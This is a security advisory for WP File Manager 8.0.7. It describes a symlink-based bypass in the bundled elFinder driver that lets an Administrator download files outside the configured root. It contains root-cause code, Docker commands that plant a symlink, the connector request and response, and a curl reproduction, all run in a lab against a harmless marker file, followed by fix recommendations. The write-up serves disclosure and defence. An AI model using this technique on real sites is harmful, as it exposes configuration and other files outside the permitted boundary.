# WP File Manager 8.0.7: Symlink-Based Filesystem Boundary Bypass

**Affected component:** elFinder LocalFileSystem driver  
**Classification:** CWE-59, Improper Link Resolution Before File Access  
**Severity:** **High**

## Summary

WP File Manager 8.0.7 can read files outside its configured elFinder root when an accessible file entry is a symbolic link pointing to another location in the container. In the tested WordPress installation, the file manager's root was `/var/www/html/`, but an authenticated download of an in-root symbolic link returned the complete contents of `/tmp/outside-test.txt`.

The response was **HTTP 200 OK** with the full **176-byte file body**. This confirms that the tested download operation crossed the configured filesystem boundary, rather than merely displaying the link or its metadata.

The symbolic link was created through Docker shell access before the test. The observed connector request required an Administrator session. Requests made as a Subscriber or without an authenticated WordPress session did not return the file.

## Vulnerability information

| Field | Details |
| --- | --- |
| Product | WP File Manager for WordPress |
| Tested version | 8.0.7 |
| Component | Bundled elFinder LocalFileSystem driver, API 2.1, revision 66 |
| Weakness | CWE-59, improper symbolic-link resolution before file access |
| Severity | **High** |
| Endpoint | `/wp-admin/admin-ajax.php` |
| Connector action | `mk_file_folder_manager` |
| File operation | `cmd=file`, `download=1` |
| Tested access | WordPress Administrator |
| Configured root | `/var/www/html/` |
| File accessed outside root | `/tmp/outside-test.txt` |
| Observed outcome | HTTP 200, 176-byte file downloaded |

### Test environment

| Component | Configuration |
| --- | --- |
| Application | WordPress in Docker at `http://localhost:8080` |
| WP File Manager | 8.0.7 |
| elFinder | API 2.1, revision 66 |
| Apache / PHP | Apache 2.4.62 (Debian), PHP 8.3.20 |
| PHP filesystem user | `www-data` (UID 33) |
| WordPress user | Administrator |

## Root cause analysis

The LocalFileSystem driver follows symbolic links. Its containment check uses normalized pathname strings, but does not verify that the **resolved file** remains within the canonical volume root.

**File:** `lib/php/elFinderVolumeLocalFileSystem.class.php`, lines 525-534

```php
protected function _inpath($path, $parent)
{
    $cwd = getcwd();
    $real_path = $this->getFullPath($path, $cwd);
    $real_parent = $this->getFullPath($parent, $cwd);
    if ($real_path && $real_parent) {
        return $real_path === $real_parent ||
            strpos($real_path, rtrim($real_parent, DIRECTORY_SEPARATOR) . DIRECTORY_SEPARATOR) === 0;
    }
    return false;
}
```

`getFullPath()` in `lib/php/elFinderVolumeDriver.class.php` (lines 6818-6877) normalizes the path text. It does not resolve the target with `realpath()`. A link located under `/var/www/html/` can therefore pass a pathname-based boundary check even when its destination is elsewhere.

The LocalFileSystem driver enables link following at line 79 and opens the supplied path using PHP's `fopen()` at lines 900-903.

```php
$this->options['followSymLinks'] = true;

protected function _fopen($path, $mode = 'rb')
{
    return fopen($path, $mode);
}
```

The WordPress AJAX handler checks the user's capability before processing the command. The tested code in `file_folder_manager.php`, lines 1427-1434, requires `manage_options` on a single-site installation or `manage_network` on Multisite.

```php
$mk_fm_required_cap = is_multisite() ? 'manage_network' : 'manage_options';
if ( ! current_user_can( $mk_fm_required_cap ) ) {
    status_header(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}
```

The issue occurs **after this authorization check**, when the filesystem driver follows the link during an otherwise permitted download.

```mermaid
flowchart TD
    A[Administrator downloads file in WP File Manager] --> B[elFinder resolves in-root entry]
    B --> C["/var/www/html/outside-link.txt"]
    C --> D["Symlink points to /tmp/outside-test.txt"]
    D --> E["PHP fopen follows the link"]
    E --> F["HTTP 200 with outside-root file contents"]
```

## Proof of concept

### Step 1. Create and verify an outside-root link

A 176-byte marker file was created at `/tmp/outside-test.txt`. A symbolic link at `/var/www/html/outside-link.txt` pointed to it. These commands apply to the isolated Docker lab used for the assessment.

```sh
docker exec -u root authgap-lab-wordpress-1 sh -lc '
  printf "%s\n" \
    "Hello, this is a test file located outside the WordPress root directory." \
    "This file is created to check whether the file manager can access files outside its allowed directory." \
    > /tmp/outside-test.txt
  chmod 644 /tmp/outside-test.txt
  ln -s /tmp/outside-test.txt /var/www/html/outside-link.txt
'
```

Verify the resolved target and compare file hashes.

```sh
docker exec authgap-lab-wordpress-1 sh -lc '
  ls -l /var/www/html/outside-link.txt
  readlink -f /var/www/html/outside-link.txt
  wc -c /tmp/outside-test.txt
  sha256sum /tmp/outside-test.txt /var/www/html/outside-link.txt
'
```

The resolved path was `/tmp/outside-test.txt`, and both paths returned matching SHA-256 values.

![Terminal verification of the symbolic link, resolved path, and matching file hashes](assets/01-link-verification.png)

*Figure 1. The in-root link resolves to the outside-root file.*

### Step 2. Locate the link in WP File Manager

The WordPress Administrator opened WP File Manager. The interface displayed `outside-link.txt` and offered the ordinary **Download** action. elFinder metadata identified the linked destination as `/tmp/outside-test.txt`.

![WP File Manager showing the symbolic-link entry and Download action](assets/02-file-manager-ui.png)

*Figure 2. The linked entry is accessible through the file manager interface.*

![elFinder metadata containing the outside-root link destination](assets/03-link-metadata.png)

*Figure 3. File metadata exposes the destination of the link.*

### Step 3. Download the file through the connector

From the authenticated Administrator session, selecting **Download** triggered the following request structure.

```http
GET /wp-admin/admin-ajax.php?cmd=file&target=l1_b3V0c2lkZS1saW5rLnR4dA&download=1&action=mk_file_folder_manager&_wpnonce=<valid-lab-nonce> HTTP/1.1
Host: localhost:8080
Cookie: <administrator-session>
```

**Observed response:**

```http
HTTP/1.1 200 OK
Content-Disposition: attachment; filename="outside-link.txt"
Content-Length: 176
Content-Type: text/plain;charset=UTF-8

Hello, this is a test file located outside the WordPress root directory.
This file is created to check whether the file manager can access files outside its allowed directory.
```

![Burp Suite response showing HTTP 200 and the full outside-root file body](assets/04-connector-response.png)

*Figure 4. The connector returned 176 bytes from the file in `/tmp/`.*

The response demonstrates an actual filesystem read beyond the configured elFinder root, not a metadata-only result.

### Step 4. Verify the connector's role restrictions

The same connector action was tested with different WordPress access contexts.

| Access context | Observed result | Outside-root file returned |
| --- | --- | --- |
| Administrator | **HTTP 200 OK**, 176-byte file body | Yes |
| Subscriber | **HTTP 403 Forbidden**, `{"error":"Access denied"}` | No |
| No WordPress session | **HTTP 400 Bad Request**, body `0` | No |

![Subscriber request returning HTTP 403 and access denied](assets/05-subscriber-denied.png)

*Figure 5. The Subscriber request was rejected by the connector.*

![Request without an authenticated session returning HTTP 400](assets/06-anonymous-denied.png)

*Figure 6. The request without a WordPress session did not return the file.*

A separate direct URL test also received HTTP 200 for `/outside-link.txt` while the link existed because Apache `FollowSymLinks` was enabled. That result concerns Apache's web-serving configuration, not the plugin connector's authorization.

The test link was removed after validation.

### Reproduction with cURL

The following command reproduces the download with a valid **local Administrator session**, a valid file-manager nonce, and the symlink already present. The target identifier applies to the tested volume.

```sh
BASE_URL='http://localhost:8080'
WP_NONCE='<nonce-from-the-test-file-manager>'

curl -sS -G "$BASE_URL/wp-admin/admin-ajax.php" \
  -b admin-session.cookies \
  -H "Referer: $BASE_URL/wp-admin/admin.php?page=wp_file_manager" \
  --data-urlencode 'action=mk_file_folder_manager' \
  --data-urlencode 'cmd=file' \
  --data-urlencode 'target=l1_b3V0c2lkZS1saW5rLnR4dA' \
  --data-urlencode 'download=1' \
  --data-urlencode "_wpnonce=$WP_NONCE" \
  -o outside-link-download.txt
```

A fresh test installation may return a different elFinder target identifier. The current value should be obtained from the file manager's own request.

## Security impact

The validated issue is a **filesystem read boundary bypass**. The connector returned file content from `/tmp/` even though the managed volume was rooted at `/var/www/html/`.

Where a reachable symlink points to another file readable by the PHP process, this behavior can expose additional container files through the file manager. Depending on filesystem permissions and the deployment, those files could include application configuration, service data, or backups.

**Severity assessment:** High. The test establishes the file-read behavior with an Administrator session and a pre-existing link.

## Recommended fix

1. **Enforce the volume boundary on resolved targets.** If the configured root is intended to be a hard filesystem boundary, reject links resolving outside it.
2. **Validate canonical paths.** Check the final resolved filesystem object for file reads, metadata lookups, and write operations, rather than relying only on normalized path strings.
3. **Avoid path-validation races.** Use race-resistant file-opening mechanisms where supported so a target cannot change between validation and access.
4. **Keep the WordPress permission checks.** Retain capability checks, nonce validation, and applicable request-origin protections in the AJAX handler.
5. **Review Apache independently.** Limit `FollowSymLinks` where publicly reachable links are not required.
6. **Add regression coverage.** Include in-root files, internal links, outside-root links, broken links, and WordPress role restrictions.

## References

- [WP File Manager on WordPress.org](https://wordpress.org/plugins/wp-file-manager/)
- [elFinder source repository](https://github.com/Studio-42/elFinder)
- [CWE-59: Improper Link Resolution Before File Access](https://cwe.mitre.org/data/definitions/59.html)

## Author:

**Simanchala Bisoyi**  
